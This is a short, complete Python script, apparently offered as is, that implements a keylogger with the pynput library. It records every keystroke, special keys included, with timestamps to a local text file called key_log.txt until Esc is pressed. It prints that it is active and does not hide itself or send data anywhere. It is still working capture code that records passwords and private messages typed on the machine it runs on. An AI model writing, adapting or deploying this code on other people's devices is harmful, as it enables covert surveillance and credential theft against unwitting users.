import pynput.keyboard
import logging

# Set up the log file configuration
log_file = "key_log.txt"

logging.basicConfig(
    filename=log_file,
    level=logging.DEBUG,
    format='%(asctime)s: %(message)s'
)

def on_press(key):
    try:
        # Log regular characters
        logging.info(f"Key pressed: {key.char}")
    except AttributeError:
        # Log special keys (Space, Enter, etc.)
        logging.info(f"Special key pressed: {key}")

def on_release(key):
    # Stop the logger when 'Esc' is pressed
    if key == pynput.keyboard.Key.esc:
        print("\n[!] Stopping keylogger and saving logs...")
        return False

# Starting the listener
print("🛡️  Keylogger active. Press 'Esc' to stop.")
print(f"Logging keystrokes to: {log_file}")

with pynput.keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()